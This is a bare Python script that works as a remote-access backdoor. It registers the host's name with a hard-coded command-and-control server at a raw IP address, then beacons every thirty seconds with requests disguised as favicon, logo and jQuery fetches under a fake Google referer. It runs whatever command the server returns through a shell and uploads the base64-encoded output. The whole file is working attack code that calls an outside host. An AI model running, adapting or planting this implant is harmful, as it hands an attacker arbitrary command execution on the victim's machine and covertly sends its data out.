import json, random, socket, string, time, urllib.request, base64

C2 = "http://178.16.52.239:8000"
HOST = socket.gethostname()
PATHS = ["/v1/status", "/favicon.ico", "/static/logo.png", "/jquery-3.3.1.min.js"]

def cb():
    return "".join(random.choice(string.ascii_lowercase) for _ in range(4))

def register(blob):
    body = json.dumps({"session": blob, "block": base64.b64encode(blob.encode()).decode()}).encode()
    req = urllib.request.Request(C2 + "/v1/init", data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    return urllib.request.urlopen(req).read()

def beacon():
    p = random.choice(PATHS)
    url = "%s%s?_=%d&cb=%s" % (C2, p, int(time.time() * 1000), cb())
    req = urllib.request.Request(url)
    req.add_header("Referer", "https://www.google.com/")
    req.add_header("Cookie", "SESSID=" + HOST)
    return urllib.request.urlopen(req).read()

def send_result(out):
    body = json.dumps({"data": base64.b64encode(out).decode()}).encode()
    req = urllib.request.Request(C2 + "/upload", data=body, method="POST")
    urllib.request.urlopen(req)

register(HOST)
while True:
    task = beacon()
    if task:
        import subprocess
        send_result(subprocess.check_output(task, shell=True))
    time.sleep(30)
